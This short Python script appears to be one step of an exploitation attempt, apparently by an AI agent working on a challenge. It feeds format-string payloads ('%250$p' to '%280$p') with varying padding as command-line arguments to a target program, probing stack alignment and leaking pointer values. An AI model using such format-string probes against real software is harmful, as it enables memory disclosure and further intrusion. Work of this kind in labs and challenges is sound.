#!/usr/bin/env python3
import sys

sys.path.insert(0, "/work/solve/attempt-codex-01")
from payload_runner_multi import run_args

print("=== NONCE:ARGV-ALIGN-PROBE-168-CODEX-01 ===")
for padlen in range(0, 8):
    extras = [b"P" * padlen, b"ABCDEF", b"", b"GHIJKL", b""]
    fmt = ".".join(f"%{i}$p" for i in range(250, 281)).encode()
    rc, out, err = run_args([fmt] + extras)
    text = out.decode("latin-1", "replace")
    print(f"=== padlen={padlen} rc={rc} ===")
    print(text)
